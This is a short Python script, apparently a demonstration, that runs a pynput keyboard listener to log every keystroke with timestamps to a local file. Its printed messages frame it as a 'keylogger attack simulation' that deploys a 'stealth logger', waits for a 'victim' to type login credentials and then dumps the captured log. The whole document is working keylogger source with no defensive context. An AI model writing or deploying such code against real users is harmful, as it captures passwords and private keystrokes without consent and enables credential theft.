
import time, os
from pynput import keyboard
import datetime

print("🚀 COMPLETE KEYLOGGER ATTACK SIMULATION")
log_file = "attack_evidence.txt"

def log_all(key):
    ts = datetime.datetime.now().strftime("%H:%M:%S")
    char = key.char if hasattr(key, 'char') else f"[{str(key).split('.')[-1]}]"
    with open(log_file, "a") as f:
        f.write(f"{ts}|{char}\n")

listener = keyboard.Listener(on_press=log_all)
listener.start()

print("✅ 1. STEALTH LOGGER DEPLOYED")
time.sleep(2)
print("✅ 2. WAITING FOR VICTIM...")
print("💡 Open NEW terminal - type login credentials!")

input("✅ 3. Press ENTER after victim types → ")

listener.stop()
print(f"\n🎯 ATTACK SUCCESSFUL!")
print(f"📄 EVIDENCE COLLECTED: {log_file}")
os.system(f"cat {log_file}")
